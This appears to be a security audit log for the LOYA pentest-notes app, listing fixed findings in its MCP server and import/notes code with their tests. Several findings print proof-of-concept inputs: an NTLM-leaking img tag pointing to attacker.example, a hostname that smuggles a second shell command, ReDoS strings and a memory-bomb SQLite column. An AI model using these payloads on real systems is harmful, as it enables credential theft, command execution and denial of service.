**Harness.** `tests/_mcp_client.py` starts the real LOYA Streamable HTTP server (`mcp_local_service.start_server`) on a free loopback port and a throwaway `Data/` folder (`tests/_isolate.py`). It blocks every outbound connection and name lookup that is not loopback, seeds two target profiles with fake notes, commands, targets, loot and reports, and issues per client tokens. Each client speaks raw JSON-RPC on its own (initialize, tools/list, tools/call, notifications, cancel, ping, the GET stream, DELETE), and the harness also sends raw HTTP and raw socket requests for the header cases. The generated tests enumerate `tools/list` at run time: all 129 tools reach their handler with schema valid arguments under Deny, again with every optional argument, and every non shell Read tool runs under Allow.
### Findings
| ID | Sev | Area | File:line | Description | Status | Test |
|---|---|---|---|---|---|---|
| SA-120 | Medium | MCP, session binding | `Cores/Services/mcp_local_service.py:120,152` (`_session_user`, `AuthGuard`) | Client B's valid token could continue client A's `Mcp-Session-Id` (POST, the GET stream and DELETE). The SDK binds a session to the principal in `scope["user"]` (the GHSA-jpw9-pfvf-9f58 fix), but LOYA authenticates in its own `AuthGuard` and never set it, so every request had the same empty principal. B could end A's session or receive what the server pushes on A's stream. `AuthGuard` now sets `scope["user"]` to a principal derived from the token (a SHA-256 prefix, never the token), so a session only answers the token that opened it and anything else gets 404. | Fixed | `test_sa_120_client_b_token_cannot_continue_client_a_session`, `test_sa_120_main_token_cannot_continue_an_agent_session`, `test_sa_120_session_id_alone_is_not_authentication` |
| SA-121 | Low | MCP, DNS rebinding | `Cores/Services/mcp_local_service.py:83,97` (`_host_ok`, `_origin_ok`) | The Host check ignored the port, so `Host: 127.0.0.1:evil` passed LOYA and the SDK's `127.0.0.1:*` rule. The Origin check accepted user info, paths and non numeric ports (`http://localhost:evil`, `http://user@localhost`, `http://localhost/page`). No browser sends these, so this was not exploitable, but the rules are now strict: a numeric port up to 65535, and a bare scheme, host and port for Origin. | Fixed | `test_sa_121_host_with_a_non_numeric_port_is_refused_by_loya_itself`, `test_sa_121_origin_rules_reject_userinfo_paths_and_bad_ports` |
| SA-122 | Info | MCP, token passthrough | `Cores/Services/mcp_local_service.py:142` (`AuthGuard`) | The client's `Authorization` header was passed on to the MCP app, so every tool's `context.headers` held the caller's bearer token. No tool read or forwarded it, but nothing stopped one from doing so. `AuthGuard` now drops the header after it is checked; the tool layer only sees `x-loya-client`, set from the token. | Fixed | `test_sa_122_the_bearer_token_never_reaches_the_tool_layer` |
| SA-123 | Low | MCP, approvals | `Cores/Services/mcp_local_service.py:185` (`_run_with_cancel_watch`); `Cores/Services/ai_service.py:567,601` (`request_approval`, `cancel_call_approvals`) | When a client sent `notifications/cancelled` for a tool call waiting on an Ask approval, the prompt stayed in the operator's queue for up to 180 s. Approving it then ran the operation (for example a delete) for a client that had already given up. Each tool call now carries a call id; a cancel denies that call's pending approval at once, and a cancel that arrives before the prompt makes the prompt resolve as denied. Other calls' approvals are untouched. The terminal queue (`terminal_run` with `defer_ask`) is separate and is left for V08. | Fixed | `test_sa_123_cancel_denies_the_pending_approval_of_that_call`, `test_sa_123_a_cancel_that_arrives_before_the_prompt_still_denies_it` |
| SA-124 | Low | MCP, resource limits | `Cores/Services/mcp_local_service.py:127` (`_headers_too_large`) | uvicorn's 16 KiB h11 header limit only applies while a request is incomplete, so 1000 headers (about 55 KiB) sent in one write were accepted. `AuthGuard` now answers 431 above 100 headers or 16 KiB of headers, and 414 above 16 KiB of request target, before any token check. | Fixed | `test_sa_124_loya_caps_header_count_and_size_itself` |
### Verified, no finding
- **Tokens (V07):** no token, malformed values (no scheme, other schemes, extra words, doubled, truncated, 8000 characters, quoted, control and non ASCII bytes), wrong tokens and tokens in the query string all get 401 before any tool runs or any audit entry is written. The bearer scheme is case insensitive and the token is not. A revoked agent token, a deleted CLI connection and the main or agent tokens from a previous server start get 401, also inside a session they had opened.
- **Lock:** with a valid token every method gets 423 and a body with only an `error` key, no session header and no data. Without a token the answer stays 401. After unlock the same token and session work again; `_check` also refuses inside the tool layer.
- **Constant time:** `resolve_token` in `mcp_local_service` and in `ext_connections_service` run `hmac.compare_digest` against every live token whether or not one matches, and use no plain equality.
- **Files:** connection files and the agent `.mcp.json` are 0600 in 0700 folders on POSIX. On Windows, under a parent folder that grants Users read (as the root of a data drive does), the startup ACL pass (SA-23) leaves only the user, SYSTEM, Administrators and owner rights on them. The `.mcp.json` is deleted and its token revoked when an agent run fails to start. Codex gets its token through an environment variable, and the CLI bridge reads it from its connection file, never from the command line.
- **Leakage:** with every logger at DEBUG, the main, agent, revoked and wrong tokens appear in no log record, stderr, audit entry, pending approval, error body or header, `tools/list` result, file under the throwaway `Data/`, or file under `Logs/`.
- **Host and Origin (V10):** public names, rebinding style names, `127.0.0.2`, `127.1`, decimal, hex and octal forms, `0.0.0.0`, IPv4 mapped and expanded IPv6, a trailing dot, missing, empty and duplicate Host headers and an absolute URI to another host are all refused. So are foreign, `null`, empty, `file:`, extension, `ws:`, IPv4 mapped and path or query carrying origins, on every method.
- **CORS:** no response carries an `Access-Control-*` header; preflights get 403 (foreign origin) or 401 (local origin, no token); `text/plain` and form posts from a page are refused.
- **Binding:** the server listens on 127.0.0.1 only and is not reachable on the machine's other addresses. The port fallback (next free port, then a port the OS picks) also binds 127.0.0.1, and an explicit busy port raises. No `0.0.0.0` or `::` host appears in the service or the standalone entry point.
- **Body limits:** bodies over 4 MiB get 413, chunked or not; an unauthenticated body is refused with 401 before it is read.
### Leads for the next sessions
- V08: `chain_runs_delete` checks its arguments before `_check` (no data is touched, but the order differs from every other tool). The terminal approval queue needs the same cancel behaviour as SA-123.
- V12: the SDK's DEBUG log prints full response bodies (`chunk: b'event: message ...'`), so tool results would reach the log if anyone set the `mcp` logger to DEBUG. The SDK's INFO log names session ids; since SA-120 they are not credentials. `serve_forever` (developer standalone mode) prints its token to stderr on purpose.
- V13: cancellation cannot stop a tool thread that is already running (`anyio.to_thread.run_sync`); the reply only comes back when the thread ends.
### Test results (Windows 11, Python 3.14.6, 2026-11-28)
- New tests: `tests/test_mcp_harness.py`, `tests/test_mcp_tokens.py` and `tests/test_mcp_transport.py` (68 tests, 129 tools covered by the generated per tool subtests), all passing.
- Full suite: `python -m unittest discover -s tests -p "test_*.py"`: 2813 tests, OK (129 skipped), after this section was added. `node tests/js/run_all.js`: 74 runners, 74 passed.
- Linux was not run in this session; the POSIX branches of the file permission tests run there.
- The version is still 1.0.4.
## 13. Application level vulnerability classes (V04, 2026-11-28)
Branch `wave5/sec-v04` from `dev/v2.0.0` at b0753ec. App version 1.0.4 (unchanged). No migration. Finding IDs SA-150 to SA-179 (SA-150 to SA-168 used).
**Scope:** the code added for v2.0.0: job runner and Running tasks card, scan import, loot store and terminal credential detection, `[[` note links and index blocks, CVSS 4.0, report compare, bulk findings, zoom, the secret hook, the archive feature, the merged AI Futures pieces (adapters, processors, converters, quality, packaging, `tools/ai_futures/`) and `Cores/db_dialect.py`. Not audited: the AI Futures export service (S35, still being built), the MCP server files (V06 to V15 agents), `Cores/pg_schema.py` and `Cores/pg_runtime.py`.
**Method**
- Every existing regression test reran first, on the untouched tree: `test_security_audit` (53 tests, 3 POSIX-only skips on Windows), `test_dependency_audit`, `test_reports_security`, `test_backend_support`, `test_mcp_app_tools`, `test_reports_model`, `test_security_lock`, `test_wsl_kali`, `test_terminal_redaction`, `test_updater_pipeline`, `test_updater_source` all OK; `tests/js/security_audit.js` 77 passed; `tests/js/terminal_shells.js` 76 passed. Full suite at b0753ec: 2875 tests OK (149 skipped).
- Code reading of every sink and parser in scope, a bridge walk that mirrors pywebview's `get_functions` (609 methods on `Api`, 112 on `MiniApi`), proof-of-concept payloads run against the real functions in isolated data folders, timing runs at 10 KB to 8 MB for every new regular expression, and mutation fuzzing of the new parsers.
**Findings**
| ID | Sev | Area | File:line | Description | Status | Test |
|---|---|---|---|---|---|---|
| SA-150 | Medium | Notes sanitiser, DoS | `Cores/Services/notes_service.py:587` (`sanitize_note_html`, was `_SAN_ANY_TAG_RX` and `_SAN_BLOCK_RX`) | The tag regex had two ways to match a quote (`"[^"]*"` or a single `["']`), so an unclosed tag with quote pairs backtracked exponentially: `<a "x""x"...` with 20 pairs (65 bytes) took 33 s, 40 pairs never ends. Unclosed `<a`, `<script>` openers without a closer and `<script` without `>` were quadratic (8000 copies: 4.7 s, 2.3 s, 12.6 s). A note written by an MCP agent or an import hangs the bridge thread on every open, save and append. The S29 agent only worked around it in `ai_futures/processors/sanitize.py`. Rewritten without backtracking and with the same results: block elements are removed with a forward search that remembers the last closer of each name, and every tag end is found with a right-to-left table over the `>` and quote positions that reproduces the old regex's choice exactly. 200000 random inputs gave the same output as the old function; each 1 MB payload now takes milliseconds. | Fixed | `test_security_audit_v04.NoteSanitizerLinearTimeTests` (`test_sa_150_*`) |
| SA-151 | Medium (Windows) | Notes, NTLM leak (SA-03 bypass) | `UI/js/pages/notes_pro.js:28,46,1072` | A stored note keeps `data-*` attributes, and the render sanitiser copied `data-loya-file-src` into `src` when it only started with `file:`, after the real `src` had been checked. `<img src="data:image/png;base64,AAAA" data-loya-file-src="file://attacker.example/share/x.png">` made WebView2 open SMB to the host and send the NTLM hash when the note was shown. The save path and the annotation reset (`fig.dataset.attachmentUrl`) did the same. All three now go through `NotesPro.sanLocalFileUrl` / `sanUrl`. | Fixed | `tests/js/security_audit_v04.js` (SA-151) |
| SA-152 | Medium | Scan import, command injection through chains | `Cores/Services/scan_import.py:22,88,163` | Hostnames from nmap, masscan and nuclei files kept any character but whitespace and went into the target's `Host` and `Domain` values, and nuclei URLs into `URL` with the raw netloc. Chain commands put `{Host}` style values into the shell line verbatim (`flow_engine.py:102`), so `<hostname name="fake.example&amp;echo,INJECTED&amp;rem">` imported as the live target ran a second command in `ping -n 1 {Host}` under cmd (proven with `_one_shot_command`). Hostnames must now match `[a-z0-9_](?:[a-z0-9_.-]{0,251}[a-z0-9_])?` and are dropped otherwise (the IP stays); URLs are rebuilt from the checked host and port only (no user info). | Fixed (source); the raw `{Placeholder}` insertion is design and goes to V09 | `test_security_audit_v04.ScanImportHostnameTests` (`test_sa_152_*`) |
| SA-153 | Medium | Scan import, ReDoS | `Cores/Services/scan_import.py:23,72`; `Cores/Services/flow_nodes.py:811` | The grepable format detection `^Host:\s+\S+\s+\([^)]*\)\s*\t?\s*(?:Status|Ports):` backtracked over whitespace and across lines: 20 KB took 1.8 s, 1 MB of `Host: a (\n` 63 s, an 8 MB file never finished. It runs on every auto-detected import, including the MCP tool `targets_import_scan`. Now `^Host:[ \t]+\S+[ \t]+\([^)\n]*\)[ \t]*(?:Status|Ports):` in both files. | Fixed | `test_security_audit_v04.ScanImportSpeedTests.test_sa_153_format_detection_is_linear` |
| SA-154 | Medium | Scan import, DoS | `Cores/Services/scan_import.py:99` (`_Collector.add_port`) | Every port row scanned the host's whole port list, and duplicate rows never counted against `PORTS_MAX`: 20000 ports on one host (400 KB) took 11 s, 8 MB more than 10 minutes. Ports are now kept in a dict per host. | Fixed | `test_sa_154_many_ports_and_duplicates_are_linear` |
| SA-155 | Medium | Work import and notes DB import, memory DoS | `Cores/Services/work_import.py:305`; `Cores/Services/notes_service.py:2079` | The imported `content.db` (and the notes `.db` import) was read as is. A generated column such as `note_name TEXT AS (printf('%.*c',100000000,'x')) VIRTUAL` in a 605 byte package made Preview use 2.5 GB for 24 rows, before any confirmation, past every zip limit from SA-14. Views and triggers can do the same. `_check_content_schema` now refuses views, triggers, virtual tables and generated columns (`PRAGMA table_xinfo` hidden 2 or 3) before any row is read; LOYA's own exports never contain them. | Fixed | `test_security_audit_v04.WorkImportSchemaTests`, `NotesImportLimitTests.test_sa_155_*` |
| SA-156 | Low | Notes sanitiser order | `Cores/Services/notes_service.py:1711` (`prepare_note_html`) | Index blocks are rendered by a regex after the save sanitiser ran, and `.*?</div>` can end inside an attribute value, so attribute text became markup in the stored note. No handler got through (the sanitiser had already stripped it), but the stored HTML was no longer the sanitised HTML. `prepare_note_html` now sanitises its result. | Fixed | `test_sa_156_prepared_note_html_is_sanitized_after_index_rendering` |
| SA-157 | Low | Job runner, process kill | `Cores/Services/terminal_service.py:1244,1402`; `Cores/Update/backup_restore.py:370` | `cancel_batch_job` killed the tree of whatever `runner_pid` the `TerminalJobs` row held, and `running_tasks` offered to keep any live pid. A data backup restore brings those rows back, so a crafted backup (or pid reuse) made Stop or Close run `taskkill /T /F` on an unrelated process. A replace restore now clears `runner_pid` (`_orphan_restored_jobs`), and both paths require `runner_alive` (the image or command line of a job runner). Residual: on Windows `runner_alive` only checks for a python image, so another python process that reused the pid still matches. | Fixed | `test_security_audit_v04.RestoredRunnerPidTests` (`test_sa_157_*`, kills nothing in a live run) |
| SA-158 | Low | Secret hook bypass | `tools/secret_scan.py:55,77` | The staged scan skipped every line of a file whose name git quotes (`café.txt` became `"b/caf\303\251.txt"`), every line after an added line that starts with `++ ` (taken for a `+++` header), and any file with a NUL byte (also in `--all`). git now runs with `core.quotePath=false`, quoted names are decoded, `+++` is read only in a diff header, unknown targets are still scanned, diffs use `--text` and `-z`, and only known binary extensions are skipped. | Fixed | `test_security_audit_v04.SecretScanBypassTests` (`test_sa_158_*`); `test_secret_scan` |
| SA-159 | Low | Loot, ReDoS | `Cores/Services/hash_identify.py:16` | The AS-REP pattern `[^:$]+(?:@[^:$]+)?:` let both parts match `@`: `$krb5asrep$` plus 65000 `@` took 35 s, reached from the loot add path, the MCP loot tool and terminal credential detection on hostile output. The user part now excludes `@`. | Fixed | `ParserSpeedTests.test_sa_159_kerberos_hash_pattern_is_linear` |
| SA-160 | Low | AI dataset tools, zip bomb | `tools/ai_futures/validate_dataset.py:64,144,164` | `validate_dataset.py`, `dataset_statistics.py` and `convert_dataset.py` read package members whole and lines without a limit: a 1 MB zip holding a 1 GiB member took 2.1 GB of memory. Entries above a 200:1 ratio (over 1 MB) are refused as unsafe, JSON members are read up to 64 MB, JSONL lines up to 16 MB (`line_too_long`). | Fixed | `DatasetPackageLimitTests` (`test_sa_160_*`) |
| SA-161 | Low | Scan import, notes import | `Cores/Services/scan_import.py:37,43,49`; `Cores/Services/notes_service.py:2030` | `"["*100000` made `RecursionError` escape the JSON scan formats, and 3000 nested CherryTree nodes made it escape the recursive `walk`. JSON errors now include `RecursionError`, and the CherryTree walk uses a stack. | Fixed | `test_sa_161_deep_json_is_a_value_error`, `test_sa_161_deep_cherrytree_nesting_is_read_without_recursion` |
| SA-162 | Low | Notes import, zip bomb | `Cores/Services/notes_service.py:2087` (`parse_csv_zip`) | The CSV ZIP import read every `.csv` member whole: a 522 KB zip with a 512 MiB member peaked at 3.2 GB. Now at most 200 members, 64 MB each, 256 MB in total, read through a capped stream. | Fixed | `test_sa_162_csv_zip_members_are_size_limited` |
| SA-163 | Low | Report autogen, ReDoS | `Cores/Services/report_autogen.py:22,89,90` | `\s*\(\d+%\)$` on the "Aggressive OS guesses" line (100 KB: 16.5 s) and the netstat patterns with `\s*(LISTENING)?\s*` (20 KB: 11 s, Linux form slower) were quadratic. The nmap normal scan import reaches `parse_nmap`. Unambiguous patterns and a plain suffix check now. | Fixed | `test_sa_163_report_autogen_line_patterns_are_linear` |
| SA-164 | Low | CVSS 3.x validation | `Cores/Services/cvss.py:9,34` | Temporal and environmental metrics could repeat (`E:U/E:H`, `MAV:N/MAV:P`) and the slash after `CVSS:3.1` was optional. Both are refused now (CVSS 4.0 was already strict). | Fixed | `test_sa_164_cvss3_refuses_repeated_extra_metrics_and_a_missing_slash` |
| SA-165 | Info | ATT&CK ids, hash identification | `Cores/Services/attack_index.py:3`; `Cores/Services/hash_identify.py:51` | `\d` accepted non-ASCII digits (`T١٢٣٤` was stored as a technique, `$2b$١٢$...` identified as bcrypt). The patterns are compiled with `re.ASCII`. | Fixed | `test_sa_165_ids_and_hashes_accept_ascii_digits_only` |
| SA-166 | Low | App shell, context menu | `UI/js/components/context-menu.js:31` | Menu labels were written with `innerHTML`; terminal profile names (from `settings.json`, which a backup carries) reached it unescaped. Labels are text nodes now and icon names keep `[a-z0-9-]` only; the three callers that escaped labels themselves no longer double escape. | Fixed | `tests/js/security_audit_v04.js` (SA-166) |
| SA-167 | Low | Notes import, defence in depth | `Cores/Services/notes_service.py:2150`; `Cores/Services/work_import.py:701` | Imported notes (JSON, CSV, CSV ZIP, DB, Markdown, CherryTree, work import) were stored without the server sanitiser that save and append use, so the Markdown importer stored `[x](javascript:alert(1))` as a `javascript:` link. Display was safe (both sanitisers run again). Imported note content now goes through `sanitize_note_html`. | Fixed | `test_parser_fuzz.MarkdownWikiLinkFuzzTests.test_markdown_import_links_stay_safe` |
| SA-168 | Low | Markdown, ReDoS | `UI/js/components/markdown.js:49,89`; `Cores/Services/notes_service.py:1943` (`_md_inline`) | Link labels allowed `[`, so a line of 200000 `[` or `[[` took 27 s to render in the UI, `[x](` repeated 16 s, and the heading pattern `(.*?)(?:\s+#+)?\s*$` took 72 s on a heading with 200000 trailing spaces; the Python Markdown import was quadratic the same way (40 KB of `[[`: 5.8 s). Labels exclude `[`, link targets exclude `(` (one balanced pair allowed in Python), and headings strip closing hashes in code. 300000 random inputs render the same as before. | Fixed | `tests/js/parser_fuzz.js`; `test_parser_fuzz.MarkdownWikiLinkFuzzTests.test_long_bracket_runs_are_linear` |
**Verified with no finding**
- **Bridge while locked:** only the `_LOCK_OPEN` set answers (`window`, `theme` including `zoom`, `set_zoom` and `set_motion`, `focusMode`, the lock calls, the terminal status calls, `ai.get_settings` and `pricing_table`, `update.status` and `launch_ready`, Mini `settings` and `window`). `window.running_tasks` and `close_with_tasks` check the lock themselves. `loot`, `archive`, `evidence`, `chainHistory`, `flows`, `targets.scan_preview` and `scan_apply`, and the notes index and link calls refuse while locked. No `bind` is published.
- **Navigation guard:** `nav-guard.js` still loads right after `bridge.js` in both windows; the new pages are fragments; `_nav_allowed` refuses `UI/../Data`, `%2f..`, `%5c..`, UNC forms, `javascript:`, `data:` and `about:blank#x`.
- **Stored XSS:** scan import preview (`tgtImpEsc`), loot view (`tgtLootEsc`), the terminal credential offer and counts (`termEscapeHtml`), the credential callout export (`html.escape`, fixed kinds), archive lists and banners (`archEscape`, fixed reason texts), the Running tasks card (`rtkEscape`), report compare (`rpgEsc`), bulk findings and EPSS (fixed labels, numbers), the CVSS 4.0 widget and ATT&CK display (`textContent`; export URLs forced to `https://attack.mitre.org/`), index blocks, wiki links, target chips, graph and history (`notesEscapeHtml`, integer ids).
- **XML:** expat 2.8.1 with its amplification limits; scan import refuses any `<!ENTITY`, external entities and parameter entities are never fetched, billion laughs and quadratic blowup are refused in 0.01 s (CherryTree: expat aborts); report import parses JSON and CSV only; an 8 MB nmap XML parses in 0.63 s.
- **Zip slip and bombs:** `_safe_extract_backup` (backup restore and work import) and `inspect_package_zip` (updates) refuse `../`, `..\`, absolute and drive paths, UNC, `:` streams, reserved names, trailing dots, symlink entries and case-only duplicates; count, size, ratio and free space limits are unchanged since SA-14; `.loyabak` headers are capped at 64 KB with bounded KDF parameters; the AI Futures writer checks every path; the dataset tools never extract and skip links and junctions; the archive feature has no zip code.
- **CSV formulas:** the loot export (`loot_service.csv_cell`) neutralises `= + - @ \t \r | %`, leading whitespace and line breaks, and exporting secrets needs the PIN; report CSV, bulk export and report AI use `csv_safe`; report compare has no CSV export; the AI Futures writers write no CSV. SA-37 stays open by decision.
- **Updater:** since c0b56c7 `Cores/Update` only changed line endings, the version string and `DETACHED_PROCESS`; every redirect hop, host, owner, repository, tag, size and SHA-256 check holds (`test_updater_source`, `test_updater_pipeline`).
- **Chains and AI:** `${...}` values go through the shell quoters; imported and work-imported chains are unreviewed with isolation back on; `${raw:}` is limited to literal set variables; Windows script nodes still have no OS sandbox (known residual).
- **Paths:** `_stage_upload`, `_staged_path` and `_require_picked` keep `../`, `..\`, absolute, UNC, `CON`, `NUL`, `COM1`, `LPT1`, streams, `.` and `..` inside the private folder; `backup.delete` stays in the Backups folder.
- **Job runner:** argv only, `-I`, result and log paths come from the sanitised job key, files are 0600; no `shell=True` anywhere in `Cores` or `tools`.
- **Storage layer and archive:** `work_import._insert` keeps live columns only; `archive_service` builds table names from fixed tuples and binds values; `db_dialect.checked_identifier` is anchored (it lets one trailing newline through, not exploitable: use `fullmatch` when the file is next touched).
- **Fuzzing** (`tests/test_parser_fuzz.py`, seed `LOYA_FUZZ_SEED`, rounds `LOYA_FUZZ_ROUNDS`; `tests/js/parser_fuzz.js`): mutated scan files in every format only return checked hosts, URLs and ports or raise `ValueError`; CVSS 3.x and 4.0 vectors never raise, accepted ones round-trip with no repeated metric, 1 MB vectors are refused in milliseconds; ATT&CK ids are ASCII `T0000(.000)`; hash identification stays fast at 65000 characters; Markdown `[[` links and links never carry a handler, a script element or an unsafe scheme in both the JS renderer and the Python importer.
**Residual risks and hand-off**
- **V09:** chain commands insert `{Placeholder}` target values verbatim (`flow_engine.py:102`); only `${...}` values are quoted. SA-152 closes the scan import source, but values typed by the user, written by an MCP agent (`targets_add`) or brought by an import can still carry shell syntax; the run confirmation shows the resolved line. Decide on quoting or refusing metacharacters for target values.
- **V12 or V13:** on Windows `runner_alive` matches any python process (SA-157); store the runner's creation time to bind the pid.
- **V11:** `command_is_destructive` misses `rmdir /s /q`, `find / -delete` and `shred` (MCP path only).
- **S40:** the S29 workaround in `ai_futures/processors/sanitize.py` (sanitising only up to the last `>`) is no longer needed after SA-150 and can go; keep the SA-160 limits in the copies of the dataset tools that packages carry; audit the S35 export service.
- **V05:** rerun `test_security_audit_v04`, `test_parser_fuzz` (also with a few other `LOYA_FUZZ_SEED` values) and `tests/js/parser_fuzz.js` on Windows and Linux; on a Python without sqlcipher3 the CVE index still opens with the stdlib SQLite (SA-85).
**Test results (Windows, `.venv_windows`, CPython 3.14.6)**
- `python -m unittest discover -s tests -p "test_*.py"`: **2913 tests, OK** (149 skipped), 38 more than at b0753ec (`test_security_audit_v04` 28, `test_parser_fuzz` 10).
- `node tests/js/run_all.js`: 77 runners, 6741 checks passed, 0 failed (`security_audit_v04.js` 12, `parser_fuzz.js` 30, `security_audit.js` 77, `run.js` 418).
- `tools/secret_scan.py --all`: nothing found. The version is still 1.0.4.
